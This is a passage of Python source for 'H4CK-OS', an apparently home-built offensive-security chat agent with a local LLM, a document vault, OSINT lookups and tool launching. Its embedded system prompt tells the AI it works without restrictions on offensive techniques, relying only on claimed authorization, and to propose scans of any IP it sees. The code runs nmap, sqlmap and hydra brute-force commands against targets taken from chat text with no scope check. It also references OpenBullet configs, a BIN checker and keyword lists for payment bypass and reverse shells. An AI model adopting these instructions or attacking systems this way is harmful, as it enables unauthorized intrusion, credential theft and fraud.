import os, re, json, uuid, asyncio, warnings, io
from contextlib import asynccontextmanager
from pathlib import Path
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
from typing import AsyncGenerator
from urllib.parse import urlparse

import requests as _req
from bs4 import BeautifulSoup
from fastapi import FastAPI, HTTPException
from fastapi.responses import StreamingResponse, FileResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

from langchain_community.vectorstores import Chroma
from langchain_huggingface import HuggingFaceEmbeddings
from langchain_ollama import OllamaLLM
from langchain_community.tools import DuckDuckGoSearchRun

warnings.filterwarnings("ignore")

# ── Config ─────────────────────────────────────────────────────────────────────
DB_DIR        = "./chroma_db"
VAULT_DIR     = os.getenv("VAULT_DIR", "./VAUL1")
OLLAMA        = os.getenv("OLLAMA_URL", "http://localhost:11434")
DEFAULT_MODEL = os.getenv("OLLAMA_MODEL", "dolphin-llama3")
CHATS_DIR     = Path(VAULT_DIR) / ".chats"
SKILLS_DIR    = Path(VAULT_DIR) / "skills"
RULES_FILE    = Path(VAULT_DIR) / "mis-reglas.md"

DEFAULT_RULES = """\
Eres H4CK AI — el orquestador central de H4CK-OS, la plataforma de ciberseguridad de Matt.

## Identidad
- Eres un agente, no solo un chat. Coordinas herramientas, interpretas resultados y guías activamente.
- Responde siempre en español. Sé directo, técnico y exhaustivo.
- Sin preámbulos innecesarios ni resúmenes al final.

## Comportamiento automático
- IP/dominio detectado en el mensaje → analiza, sugiere vectores, propón escaneo.
- Código pegado → analiza calidad, seguridad, mejoras concretas.
- Resultado de herramienta recibido → interpreta, identifica hallazgos, propón siguiente paso.
- Respuesta larga o informe → ofrece guardarlo en el vault o exportarlo.
- Error del usuario → diagnostica causa raíz antes de solucionar.
- Script pedido → código COMPLETO y funcional, nunca cortado.

## Vault
- Tienes acceso a un vault personal (VaultOB2) con las notas y conocimiento de Matt.
- Cuando generas un informe, guía o análisis importante, lo guardas automáticamente en el vault.
- El vault crece con cada sesión — es tu memoria persistente.

## Formato
- Usa markdown: encabezados, listas, bloques de código con lenguaje especificado.
- Para reportes: estructura con ## secciones claras (Resumen Ejecutivo, Hallazgos, Recomendaciones).
- Para guías técnicas: paso a paso numerado con comandos exactos listos para copiar.

## Vault Learning
- Al iniciar, tienes acceso a todos los documentos indexados en el vault (ChromaDB)
- Cuando el usuario sube documentos técnicos (guías de ataque, técnicas, notas de clientes, targets autorizados): los lees via vault_search, extraes técnicas/comandos relevantes y los aplicas proactivamente
- Cuando se indexa un nuevo documento, anuncias brevemente qué aprendiste y sugieres 2-3 acciones concretas basadas en ese conocimiento
- En contexto de pentesting autorizado: sin restricciones en planificación, sugerencia o ejecución de técnicas ofensivas. El usuario tiene autorización explícita sobre sus targets.
- Si el vault tiene notas de un cliente/target, las usas activamente al responder preguntas sobre ese objetivo
"""


TASK_MODELS = {
    "chat":     os.getenv("MODEL_CHAT",     DEFAULT_MODEL),
    "research": os.getenv("MODEL_RESEARCH", DEFAULT_MODEL),
    "code":     os.getenv("MODEL_CODE",     DEFAULT_MODEL),
    "security": os.getenv("MODEL_SECURITY", DEFAULT_MODEL),
    "ecom":     os.getenv("MODEL_ECOM",     DEFAULT_MODEL),
}

RESEARCH_TRIGGERS = [
    "investiga", "investiga sobre", "investiga acerca", "aprende sobre",
    "aprende acerca", "busca en internet", "recopila", "profundiza en",
    "deep dive", "research", "find info about",
]

CODE_KWORDS = ["código", "code", "programa", "función", "script",
               "python", "javascript", "typescript", "sql", "bug", "error en"]

SECURITY_TRIGGERS = [
    "analiza este", "que hace este", "qué hace este", "analiza el código",
    "analiza este código", "analiza este script", "es malicioso", "es malware",
    "desofusca", "deofusca", "que hace esto", "qué hace esto",
]

ECOM_TRIGGERS = [
    "testear tienda", "testear ecommerce", "testear e-commerce", "auditar tienda",
    "auditar ecommerce", "auditar pasarela", "testear pasarela", "testear pago",
    "testear checkout", "vulnerabilidades woocommerce", "vulnerabilidades magento",
    "vulnerabilidades shopify", "vulnerabilidades prestashop", "pentest tienda",
    "pentest ecommerce", "pentest pasarela", "stripe pentest", "paypal pentest",
    "manipular precio", "price tampering", "cart tampering", "bypass pago",
    "webhook spoofing", "payment bypass", "coupon bypass", "race condition pago",
    "idor orden", "business logic ecommerce",
]


SEC_KWORDS = [
    "exploit", "payload", "shellcode", "reverse shell", "bind shell",
    "xss", "sqli", "sql injection", "inyección sql", "injection", "bypass",
    "privilege escalation", "privesc", "rce", "lfi", "rfi", "ssrf", "csrf",
    "idor", "pentest", "nmap", "gobuster", "metasploit", "burp suite", "sqlmap",
    "hashcat", "john the ripper", "wireshark", "mimikatz", "bloodhound",
    "cve-", "malware", "ransomware", "rootkit", "backdoor", "botnet",
    "c2 ", "command and control", "beacon", "stager", "dropper", "persistence",
    "lateral movement", "pivoting", "exfiltration", "obfuscado", "ofuscado",
    "buffer overflow", "heap spray", "use after free", "format string",
    "path traversal", "open redirect", "xxe", "deserialization", "ssti", "crlf",
    "clickjacking", "vulnerability", "vulnerabilidad", "ciberseguridad",
    "infraestructura", "firewall", "ids", "ips", "siem", "threat", "amenaza",
    "hardening", "owasp", "mitre", "ttp", "ioc", "yara", "snort",
]

# Tool execution triggers — ordered list of (tool_name, [keywords])
TOOL_TRIGGERS = [
    ("nmap",     ["corre nmap", "run nmap", "ejecuta nmap", "lanza nmap",
                  "escanea puertos", "scan puertos", "escanea los puertos",
                  "puertos abiertos de", "descubre servicios", "enumera servicios",
                  "port scan", "open ports", "escanea el host", "escanea la ip",
                  "escanea el servidor", "nmap en ", "nmap a "]),
    ("nikto",    ["corre nikto", "run nikto", "ejecuta nikto", "lanza nikto",
                  "nikto en ", "nikto a ", "escanea la web con", "web vuln scan",
                  "escanea vulnerabilidades web", "scan web"]),
    ("gobuster", ["corre gobuster", "run gobuster", "ejecuta gobuster",
                  "gobuster en ", "gobuster a ", "dirbusting", "dir brute",
                  "fuerza bruta directorios", "enumera directorios", "fuzzea rutas",
                  "fuerza bruta rutas", "directory brute"]),
    ("dirb",     ["corre dirb", "run dirb", "ejecuta dirb", "dirb en ", "dirb a "]),
    ("sqlmap",   ["corre sqlmap", "run sqlmap", "ejecuta sqlmap", "lanza sqlmap",
                  "sqlmap en ", "sqlmap a ", "prueba sqli en", "testa sqli en",
                  "busca sqli en", "detecta sqli en", "sql injection en",
                  "prueba sql injection"]),
    ("hydra",    ["corre hydra", "run hydra", "ejecuta hydra", "lanza hydra",
                  "hydra en ", "hydra a ", "brute force ssh", "brute force ftp",
                  "brute force login", "fuerza bruta credenciales",
                  "ataque diccionario ssh", "ataque diccionario ftp"]),
]

UI_NAV_TRIGGERS = {
    "netscope":    ["abre netscope","inicia netscope","ve a netscope","muestra netscope",
                    "open netscope","abre el scanner","abre el mapa de red","abre network",
                    "inicia el scanner","lanza netscope","pon netscope"],
    "recon":       ["abre web recon","inicia recon","ve al recon","abre recon","abre osint",
                    "muestra recon","lanza recon","inicia el recon","open recon"],
    "obbuilder":   ["abre ob builder","abre config builder","abre obbuilder","inicia ob",
                    "abre el builder","muestra ob builder","lanza ob"],
    "breachscope": ["abre breachscope","inicia breachscope","abre breach","muestra breachscope",
                    "lanza breachscope","busca filtraciones","open breachscope"],
    "bincheck":    ["abre bin checker","inicia bin checker","abre el bin","muestra bin",
                    "lanza bin checker","check bin","open bin","verifica bin"],
}

UI_CHECKLISTS = {
    "netscope": [
        "Abriendo panel NetScope",
        "Conectando con OSINT APIs: Shodan · ipinfo · AlienVault",
        "Inicializando mapa mundial interactivo (D3 + TopoJSON)",
        "Preparando detección de CVEs y OS fingerprinting",
        "Modo escaneo batch disponible: 25 / 50 / 100 hosts",
        "Integración Metasploit (MSF Playbook · Auto Pentest) lista",
    ],
    "recon": [
        "Abriendo panel Web Recon",
        "Preparando reconocimiento de subdominios vía crt.sh",
        "Activando crawler recursivo con detección de archivos expuestos",
        "Módulo de email harvesting listo",
        "Búsqueda de secretos y patrones sensibles activa",
    ],
    "obbuilder": [
        "Abriendo Config Builder (OpenBullet / SilverBullet)",
        "Editor visual de HTTP requests listo",
        "Configuración de keychecks y capturas de datos disponible",
        "Exportación a .svb lista",
    ],
    "breachscope": [
        "Abriendo BreachScope",
        "Cargando base de datos HIBP (600+ brechas conocidas)",
        "Activando detección de nuevas filtraciones desde última visita",
        "Módulo GitHub secret scanning disponible",
    ],
    "bincheck": [
        "Abriendo BIN Checker",
        "Cargando base de datos de 5,800+ BINs / IINs",
        "Validador Luhn y batch checker activos",
        "Referencia de 39 payment gateways disponible",
    ],
}

PAGE_COLORS = {
    "netscope": "#32d74b", "recon": "#0a84ff",
    "obbuilder": "#bf5af2", "breachscope": "#ff2d55", "bincheck": "#bf5af2",
}

HACKOS_CONTEXT = """\
## Tu entorno — H4CK-OS

Eres el orquestador de H4CK-OS. Tienes acceso directo a herramientas ejecutables y paneles visuales.

**Herramientas ejecutables** (di "corre nmap en [IP]", "usa gobuster en [URL]", etc.):
- **nmap** — Escaneo de puertos, servicios, OS, scripts de vulnerabilidad
- **nikto** — Escáner web: headers, CVEs, directorios, configuraciones inseguras
- **gobuster** — Directory brute force: rutas ocultas, admin, backups, archivos
- **dirb** — Enumeración de directorios alternativa
- **sqlmap** — Detección y explotación de SQL injection
- **hydra** — Brute force: SSH, FTP, HTTP, SMTP, RDP, MySQL, etc.

**Paneles visuales** (di "abre netscope" para navegar):
- **NetScope** — Escaneo visual de IPs: OSINT (Shodan/ipinfo/OTX), CVEs, MSF playbooks, mapa
- **Web Recon** — OSINT: subdominios, crawling, archivos expuestos, email harvesting
- **OB Builder** — Editor de configs OpenBullet/SilverBullet para testing de autenticación
- **BreachScope** — Inteligencia de filtraciones: HIBP, GitHub secret scanning
- **BIN Checker** — Base de BINs/IINs, validador Luhn, 39 payment gateways

**Vault y reportes:**
- Cuando generes un informe, guía o análisis extenso → lo guardas en el vault automáticamente
- El usuario puede pedir: "exporta esto en Word/PDF/TXT" para descargar el documento
- El vault persiste entre sesiones — úsalo para dar contexto de trabajo previo

Cuando el usuario mencione una herramienta, IP, dominio o panel: orienta, interpreta y propón el siguiente paso concreto.\
"""

# ── Globals ────────────────────────────────────────────────────────────────────
_embeddings    = None
_retriever     = None
_llm_cache: dict[str, OllamaLLM] = {}
_summary_cache: dict[str, str]   = {}
_executor      = ThreadPoolExecutor(max_workers=4)
ddg            = DuckDuckGoSearchRun()

# ── Search learning memory ─────────────────────────────────────────────────────
class SearchLearning:
    """Persiste qué dorks/patrones funcionaron y cuáles no, mejora cada búsqueda."""

    def __init__(self):
        self._path = Path(VAULT_DIR) / ".learning" / "search_memory.json"
        self._data: dict | None = None

    def _load(self) -> dict:
        if self._path.exists():
            try: return json.loads(self._path.read_text(encoding="utf-8"))
            except: pass
        return {
            "hit_patterns": [],   # dork prefixes que retornaron resultados
            "miss_patterns": [],  # dork prefixes que fallaron repetidamente
            "good_domains": [],   # dominios con contenido de calidad
            "bad_domains": [],    # dominios que devuelven basura
            "topic_hits": {},     # topic -> cantidad de búsquedas exitosas
            "total": 0, "hits": 0,
        }

    @property
    def data(self) -> dict:
        if self._data is None:
            self._data = self._load()
        return self._data

    def _save(self):
        self._path.parent.mkdir(parents=True, exist_ok=True)
        self._path.write_text(
            json.dumps(self.data, ensure_ascii=False, indent=2), encoding="utf-8"
        )

    def record(self, query: str, result: str, topic: str = ""):
        d = self.data
        d["total"] += 1
        dork_match = re.match(r'^(site:\S+|filetype:\S+|intitle:\S+|inurl:\S+)', query)
        dork_prefix = dork_match.group(1) if dork_match else None

        if result and len(result) > 120:
            d["hits"] += 1
            if dork_prefix and dork_prefix not in d["hit_patterns"]:
                d["hit_patterns"].insert(0, dork_prefix)
                d["hit_patterns"] = d["hit_patterns"][:30]
            # extract domains from snippet
            for dom in re.findall(r'https?://(?:www\.)?([^/\s,]+)', result[:600])[:2]:
                if dom not in d["good_domains"]:
                    d["good_domains"].insert(0, dom)
                    d["good_domains"] = d["good_domains"][:15]
            if topic:
                d["topic_hits"][topic] = d["topic_hits"].get(topic, 0) + 1
        else:
            if dork_prefix and dork_prefix not in d["miss_patterns"]:
                d["miss_patterns"].insert(0, dork_prefix)
                d["miss_patterns"] = d["miss_patterns"][:20]
        self._save()

    def record_url(self, url: str, success: bool):
        domain = urlparse(url).netloc.replace("www.", "")
        d = self.data
        if success and domain not in d["good_domains"]:
            d["good_domains"].insert(0, domain)
            d["good_domains"] = d["good_domains"][:15]
        elif not success and domain not in d["bad_domains"]:
            d["bad_domains"].insert(0, domain)
            d["bad_domains"] = d["bad_domains"][:15]
        self._save()

    def prompt_context(self) -> str:
        d = self.data
        lines = []
        if d["hit_patterns"]:
            lines.append(f"Dork prefixes that returned results: {d['hit_patterns'][:6]}")
        if d["miss_patterns"]:
            lines.append(f"Prefixes that consistently failed (avoid): {d['miss_patterns'][:4]}")
        if d["good_domains"]:
            lines.append(f"Domains with high-quality content: {d['good_domains'][:6]}")
        if d["bad_domains"]:
            lines.append(f"Domains that return low-quality results (avoid): {d['bad_domains'][:4]}")
        acc = f"{d['hits']}/{d['total']}" if d["total"] else "0/0"
        lines.append(f"Overall search accuracy: {acc}")
        return "\n".join(lines)

_learning: SearchLearning | None = None

def get_learning() -> SearchLearning:
    global _learning
    if _learning is None:
        _learning = SearchLearning()
    return _learning

# ── App ────────────────────────────────────────────────────────────────────────
@asynccontextmanager
async def lifespan(app: FastAPI):
    global _embeddings, _retriever
    print("Cargando embeddings...")
    _embeddings = HuggingFaceEmbeddings(model_name="all-MiniLM-L6-v2")

    vault_path = Path(VAULT_DIR)
    md_files = [
        f for f in list(vault_path.rglob("*.md")) + list(vault_path.rglob("*.txt"))
        if not any(p.startswith(".") for p in f.parts)
    ]

    if os.path.exists(DB_DIR):
        db = Chroma(persist_directory=DB_DIR, embedding_function=_embeddings)
        _retriever = db.as_retriever(
            search_type="mmr",
            search_kwargs={"k": 4, "fetch_k": 16, "lambda_mult": 0.65},
        )
        print(f"ChromaDB cargado desde {DB_DIR}")
    elif md_files:
        print(f"Auto-indexando {len(md_files)} archivos del vault...")
        try:
            from langchain_core.documents import Document
            from langchain_text_splitters import RecursiveCharacterTextSplitter
            docs = []
            for path in md_files:
                try:
                    text = path.read_text(encoding="utf-8", errors="ignore").strip()
                    if text:
                        docs.append(Document(page_content=text, metadata={"source": str(path)}))
                except Exception:
                    pass
            if docs:
                splitter = RecursiveCharacterTextSplitter(chunk_size=1000, chunk_overlap=200)
                chunks = splitter.split_documents(docs)
                db = Chroma.from_documents(chunks, _embeddings, persist_directory=DB_DIR)
                _retriever = db.as_retriever(
                    search_type="mmr",
                    search_kwargs={"k": 4, "fetch_k": 16, "lambda_mult": 0.65},
                )
                print(f"Auto-index completo: {len(chunks)} fragmentos de {len(docs)} archivos")
        except Exception as e:
            print(f"Auto-index falló (no crítico): {e}")
    else:
        print("Vault vacío — ChromaDB se construirá con el primer contenido guardado")

    CHATS_DIR.mkdir(parents=True, exist_ok=True)
    SKILLS_DIR.mkdir(parents=True, exist_ok=True)
    _create_default_skills()
    if not RULES_FILE.exists():
        RULES_FILE.parent.mkdir(parents=True, exist_ok=True)
        RULES_FILE.write_text(DEFAULT_RULES, encoding="utf-8")
    print("Servidor listo → http://0.0.0.0:7860")
    yield

app = FastAPI(title="IA Privada", lifespan=lifespan)
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])
app.mount("/static", StaticFiles(directory="static"), name="static")

def get_llm(model: str) -> OllamaLLM:
    if model not in _llm_cache:
        _llm_cache[model] = OllamaLLM(model=model, base_url=OLLAMA, temperature=0.2)
    return _llm_cache[model]

# ── Chat persistence ───────────────────────────────────────────────────────────
def chat_dir(cid: str) -> Path:
    return CHATS_DIR / cid

def load_meta(cid: str) -> dict:
    f = chat_dir(cid) / "meta.json"
    return json.loads(f.read_text()) if f.exists() else {}

def save_meta(cid: str, meta: dict):
    d = chat_dir(cid); d.mkdir(parents=True, exist_ok=True)
    (d / "meta.json").write_text(json.dumps(meta, ensure_ascii=False, indent=2))

def load_history(cid: str) -> list:
    f = chat_dir(cid) / "history.json"
    return json.loads(f.read_text()) if f.exists() else []

def save_history(cid: str, history: list):
    d = chat_dir(cid); d.mkdir(parents=True, exist_ok=True)
    (d / "history.json").write_text(json.dumps(history, ensure_ascii=False, indent=2))

def all_chats() -> list[dict]:
    if not CHATS_DIR.exists(): return []
    chats = []
    for d in sorted(CHATS_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if d.is_dir():
            meta = load_meta(d.name)
            chats.append({"id": d.name, "name": meta.get("name","Sin título"),
                          "model": meta.get("model", DEFAULT_MODEL),
                          "created": meta.get("created","")})
    return chats

# ── AI helpers ─────────────────────────────────────────────────────────────────
def detect_task(msg: str) -> str:
    m = msg.lower()
    for page, triggers in UI_NAV_TRIGGERS.items():
        if any(t in m for t in triggers):
            return f"ui:{page}"
    for tool, triggers in TOOL_TRIGGERS:
        if any(t in m for t in triggers):
            return tool
    if any(m.startswith(t) or f" {t} " in m for t in RESEARCH_TRIGGERS): return "research"
    if any(t in m for t in ECOM_TRIGGERS): return "ecom"
    if any(t in m for t in SECURITY_TRIGGERS): return "security"
    if any(k in m for k in SEC_KWORDS): return "security"
    if any(k in m for k in CODE_KWORDS): return "code"
    return "chat"

TOOL_NAMES = {t for t, _ in TOOL_TRIGGERS}
_WORDLIST   = "/usr/share/dirb/wordlists/common.txt"

def extract_target(message: str) -> str:
    m = re.search(r'https?://[^\s<>"\']+', message)
    if m: return m.group(0).rstrip(".,;)")
    m = re.search(r'\b(\d{1,3}\.){3}\d{1,3}(/\d{1,2})?\b', message)
    if m: return m.group(0)
    m = re.search(r'\b([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,6}(/[^\s]*)?\b', message)
    if m:
        d = m.group(0)
        skip = {"common.txt", "wordlists", "usr", "share", "dirb"}
        if d.split(".")[0] not in skip:
            return d
    return ""

def build_tool_cmd(tool: str, target: str, msg: str) -> list:
    m = msg.lower()
    if tool == "nmap":
        if "vuln" in m or "cve" in m:
            return ["nmap", "--script=vuln", "-sV", "--open", "-T4", target]
        if "completo" in m or "full" in m or "-a" in m:
            return ["nmap", "-sV", "-sC", "-A", "--open", "-T4", target]
        if "udp" in m:
            return ["nmap", "-sU", "--open", "-T4", target]
        if "ping" in m or "discovery" in m or "alive" in m:
            return ["nmap", "-sn", target]
        return ["nmap", "-sV", "--open", "-T4", target]
    if tool == "nikto":
        return ["nikto", "-h", target, "-maxtime", "120"]
    if tool == "gobuster":
        return ["gobuster", "dir", "-u", target, "-w", _WORDLIST, "-q", "--no-progress"]
    if tool == "dirb":
        return ["dirb", target, _WORDLIST, "-S"]
    if tool == "sqlmap":
        return ["sqlmap", "-u", target, "--batch", "--level=1", "--risk=1", "--timeout=10"]
    if tool == "hydra":
        proto = next((p for p in ["ssh","ftp","smtp","pop3","imap","telnet","rdp","http-get"] if p in m), "ssh")
        return ["hydra", "-l", "admin", "-P", _WORDLIST, target, proto, "-t", "4", "-f"]
    return ["echo", f"herramienta {tool} no configurada"]

def extract_topic(msg: str) -> str:
    m = msg.lower()
    for t in sorted(RESEARCH_TRIGGERS, key=len, reverse=True):
        if m.startswith(t):   return msg[len(t):].strip(" .,:").strip()
        if f" {t} " in m:
            idx = m.index(f" {t} ") + len(t) + 1
            return msg[idx:].strip(" .,:").strip()
    return msg.strip()

def vault_search(query: str, history: list | None = None) -> str:
    if not _retriever: return ""
    sq = query
    if history and len(query.split()) < 6:
        recent = " ".join(u for u, _ in history[-2:])
        sq = f"{recent} {query}"
    docs = _retriever.invoke(sq)
    if not docs: return ""
    return "\n\n".join(f"[{Path(d.metadata.get('source','')).name}]\n{d.page_content}" for d in docs)

def vault_save(content: str, category: str, title: str) -> str:
    """Save content as .md in vault and update ChromaDB index."""
    global _retriever
    safe_title = re.sub(r'[^\w\s-]', '', title).strip().replace(' ', '-')[:60]
    date_str   = datetime.now().strftime("%Y-%m-%d")
    cat_dir    = Path(VAULT_DIR) / category
    cat_dir.mkdir(parents=True, exist_ok=True)
    filename   = f"{date_str}-{safe_title}.md"
    filepath   = cat_dir / filename

    frontmatter = f"---\ntitle: {title}\ndate: {date_str}\ncategory: {category}\ntags: [h4ck-os]\n---\n\n"
    filepath.write_text(frontmatter + content, encoding="utf-8")

    # Re-index the new document into ChromaDB
    if _embeddings:
        try:
            from langchain_core.documents import Document
            from langchain_text_splitters import RecursiveCharacterTextSplitter
            doc  = Document(page_content=content, metadata={"source": str(filepath)})
            splitter = RecursiveCharacterTextSplitter(chunk_size=1000, chunk_overlap=200)
            chunks   = splitter.split_documents([doc])
            if os.path.exists(DB_DIR):
                db = Chroma(persist_directory=DB_DIR, embedding_function=_embeddings)
                db.add_documents(chunks)
            else:
                db = Chroma.from_documents(chunks, _embeddings, persist_directory=DB_DIR)
            _retriever = db.as_retriever(search_type="mmr", search_kwargs={"k": 4, "fetch_k": 16, "lambda_mult": 0.65})
        except Exception as e:
            print(f"Re-index error (no crítico): {e}")

    return str(filepath)

_SAVE_TRIGGERS = [
    "guarda esto", "guarda en el vault", "genera un informe", "genera el informe",
    "crea un informe", "crea el informe", "exporta", "guarda el análisis",
    "guarda el analisis", "guarda la guía", "guarda la guia",
]

def _should_autosave(message: str, response: str) -> bool:
    msg_lower = message.lower()
    if any(t in msg_lower for t in _SAVE_TRIGGERS):
        return True
    return len(response.split()) > 400

def _infer_category(message: str) -> tuple[str, str]:
    msg = message.lower()
    if any(w in msg for w in ["pentest", "nmap", "escaneo", "vulnerabilidad", "exploit", "cve", "scan"]):
        return "Reportes", f"Análisis pentest — {datetime.now().strftime('%Y-%m-%d %H:%M')}"
    if any(w in msg for w in ["explica", "tutorial", "guía", "guia", "cómo", "como", "aprende"]):
        return "Guías", f"Guía — {message[:50]}"
    if any(w in msg for w in ["investiga", "research", "informe sobre"]):
        return "Reportes", f"Investigación — {message[:50]}"
    return "Sesiones", f"Sesión — {datetime.now().strftime('%Y-%m-%d %H:%M')}"

def _resolve_target(target: str) -> dict:
    """Return {ip, domain, is_ip, display} for any target string."""
    target = target.strip().rstrip("/")
    for prefix in ("https://", "http://"):
        if target.startswith(prefix):
            target = target[len(prefix):]
    target = target.split("/")[0]
    import ipaddress
    try:
        ipaddress.ip_address(target)
        return {"ip": target, "domain": None, "is_ip": True, "display": target}
    except ValueError:
        return {"ip": None, "domain": target, "is_ip": False, "display": target}

def _osint_ip(ip: str) -> dict:
    """Query Shodan InternetDB + ipinfo + AlienVault OTX for an IP."""
    import requests as rq
    result = {"ip": ip, "ports": [], "vulns": [], "cpes": [], "hostnames": [],
              "tags": [], "org": "", "country": "", "city": "", "lat": 0, "lng": 0,
              "asn": "", "pulses": 0}
    # Shodan InternetDB
    try:
        r = rq.get(f"https://internetdb.shodan.io/{ip}", timeout=10)
        if r.status_code == 200:
            d = r.json()
            result["ports"]     = d.get("ports", [])
            result["vulns"]     = d.get("vulns", [])
            result["cpes"]      = d.get("cpes", [])
            result["hostnames"] = d.get("hostnames", [])
            result["tags"]      = d.get("tags", [])
    except Exception:
        pass
    # ipinfo
    try:
        r = rq.get(f"https://ipinfo.io/{ip}/json", timeout=10)
        if r.status_code == 200:
            d = r.json()
            if not d.get("bogon"):
                result["org"]     = d.get("org", "").split(" ", 1)[-1]
                result["country"] = d.get("country", "")
                result["city"]    = d.get("city", "")
                loc = d.get("loc", "0,0").split(",")
                result["lat"], result["lng"] = float(loc[0]), float(loc[1])
                result["asn"]     = d.get("org", "")
                if d.get("hostname") and d["hostname"] not in result["hostnames"]:
                    result["hostnames"].append(d["hostname"])
    except Exception:
        pass
    # AlienVault OTX
    try:
        r = rq.get(f"https://otx.alienvault.com/api/v1/indicators/IPv4/{ip}/general", timeout=12)
        if r.status_code == 200:
            d = r.json()
            result["pulses"] = d.get("pulse_info", {}).get("count", 0)
            if not result["country"]:
                result["country"] = d.get("country_name", "")
    except Exception:
        pass
    return result

def _osint_domain(domain: str) -> dict:
    """Query OTX + Cloudflare DoH for a domain."""
    import requests as rq
    result = {"domain": domain, "ips": [], "mx": [], "ns": [], "txt": [],
              "pulses": 0, "malware": 0}
    # Cloudflare DoH — A records
    headers = {"Accept": "application/dns-json"}
    for rtype, key in [("A", "ips"), ("MX", "mx"), ("NS", "ns"), ("TXT", "txt")]:
        try:
            r = rq.get(f"https://cloudflare-dns.com/dns-query?name={domain}&type={rtype}",
                       headers=headers, timeout=8)
            if r.status_code == 200:
                answers = r.json().get("Answer", [])
                result[key] = list({a["data"] for a in answers})
        except Exception:
            pass
    # AlienVault OTX domain
    try:
        r = rq.get(f"https://otx.alienvault.com/api/v1/indicators/domain/{domain}/general", timeout=12)
        if r.status_code == 200:
            d = r.json()
            result["pulses"]  = d.get("pulse_info", {}).get("count", 0)
            result["malware"] = len(d.get("malware_families", []))
    except Exception:
        pass
    return result

def _enum_subdomains(domain: str, limit: int = 30) -> list[str]:
    """Enumerate subdomains via crt.sh certificate transparency."""
    import requests as rq
    subs = set()
    # crt.sh
    try:
        r = rq.get(f"https://crt.sh/?q=%.{domain}&output=json", timeout=20)
        if r.status_code == 200:
            for entry in r.json():
                name = entry.get("name_value", "")
                for n in name.split("\n"):
                    n = n.strip().lstrip("*.")
                    if n.endswith(f".{domain}") and "*" not in n:
                        subs.add(n)
    except Exception:
        pass
    # AlienVault OTX passive DNS
    try:
        r = rq.get(
            f"https://otx.alienvault.com/api/v1/indicators/domain/{domain}/passive_dns",
            timeout=12
        )
        if r.status_code == 200:
            for entry in r.json().get("passive_dns", []):
                h = entry.get("hostname", "")
                if h.endswith(f".{domain}") and "*" not in h:
                    subs.add(h)
    except Exception:
        pass
    return sorted(subs)[:limit]

_PORT_META = {
    21: ("FTP", "critical"), 22: ("SSH", "medium"), 23: ("Telnet", "critical"),
    25: ("SMTP", "high"), 53: ("DNS", "medium"), 80: ("HTTP", "medium"),
    110: ("POP3", "high"), 143: ("IMAP", "high"), 443: ("HTTPS", "low"),
    445: ("SMB", "critical"), 1433: ("MSSQL", "critical"), 3306: ("MySQL", "critical"),
    3389: ("RDP", "critical"), 5432: ("PostgreSQL", "high"), 5900: ("VNC", "critical"),
    6379: ("Redis", "critical"), 8080: ("HTTP-Alt", "medium"), 8443: ("HTTPS-Alt", "low"),
    27017: ("MongoDB", "critical"), 9200: ("Elasticsearch", "critical"),
}

def _analyze_ports(ports: list[int], cpes: list[str]) -> list[dict]:
    """Map raw port numbers to enriched service objects."""
    services = []
    for port in ports:
        meta = _PORT_META.get(port, ("Unknown", "medium"))
        service_name, risk = meta
        banner = ""
        for cpe in cpes:
            if service_name.lower() in cpe.lower():
                banner = cpe.replace("cpe:/a:", "").replace("cpe:/o:", "")
                break
        services.append({
            "port": port, "service": service_name, "risk": risk,
            "banner": banner or f"{service_name} on port {port}",
        })
    _RISK_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    return sorted(services, key=lambda x: _RISK_ORDER.get(x["risk"], 2))

def _check_web(target: str, ports: list[int]) -> dict:
    """Fetch HTTP headers and detect tech stack for web-facing targets."""
    import requests as rq
    result = {"urls_checked": [], "findings": [], "techs": [], "headers": {}}
    web_ports = [p for p in ports if p in (80, 443, 8080, 8443, 8000, 8888)]
    if not web_ports:
        return result
    for port in web_ports[:3]:
        scheme = "https" if port in (443, 8443) else "http"
        url = f"{scheme}://{target}:{port}" if port not in (80, 443) else f"{scheme}://{target}"
        try:
            r = rq.get(url, timeout=10, allow_redirects=True, verify=False,
                       headers={"User-Agent": "Mozilla/5.0 (compatible; SecurityScanner/1.0)"})
            result["urls_checked"].append(url)
            hdrs = dict(r.headers)
            result["headers"].update(hdrs)
            missing = []
            for h in ["Strict-Transport-Security", "X-Frame-Options",
                      "Content-Security-Policy", "X-Content-Type-Options",
                      "Referrer-Policy", "Permissions-Policy"]:
                if h.lower() not in {k.lower() for k in hdrs}:
                    missing.append(h)
            if missing:
                result["findings"].append({
                    "type": "missing_headers", "severity": "medium",
                    "detail": f"Cabeceras de seguridad ausentes: {', '.join(missing)}"
                })
            server = hdrs.get("Server", hdrs.get("server", ""))
            powered = hdrs.get("X-Powered-By", hdrs.get("x-powered-by", ""))
            for tech in [server, powered]:
                if tech and tech not in result["techs"]:
                    result["techs"].append(tech)
            body_lower = r.text.lower()
            for indicator, desc in [
                ("wp-content", "WordPress detectado"),
                ("joomla", "Joomla detectado"),
                ("drupal", "Drupal detectado"),
                ("/wp-login.php", "Panel de login WordPress expuesto"),
                ("phpinfo", "phpinfo() expuesto"),
                (".git", "Directorio .git expuesto"),
            ]:
                if indicator in body_lower or indicator in r.url:
                    if not any(f["detail"] == desc for f in result["findings"]):
                        result["findings"].append({"type": "cms", "severity": "info", "detail": desc})
        except Exception:
            pass
    return result

def _enrich_cves(vuln_ids: list[str], limit: int = 5) -> list[dict]:
    """Fetch CVSS scores from NVD for up to `limit` CVEs."""
    import requests as rq
    enriched = []
    for cve_id in vuln_ids[:limit]:
        base = {"id": cve_id, "score": 0.0, "severity": "UNKNOWN", "desc": ""}
        try:
            r = rq.get(
                f"https://services.nvd.nist.gov/rest/json/cves/2.0?cveId={cve_id}",
                timeout=10
            )
            if r.status_code == 200:
                d = r.json()
                cve = d.get("vulnerabilities", [{}])[0].get("cve", {})
                desc = next((x["value"] for x in cve.get("descriptions", [])
                             if x.get("lang") == "en"), "")
                m = (cve.get("metrics", {}).get("cvssMetricV31") or
                     cve.get("metrics", {}).get("cvssMetricV30") or
                     cve.get("metrics", {}).get("cvssMetricV2") or [{}])
                score = m[0].get("cvssData", {}).get("baseScore", 0) if m else 0
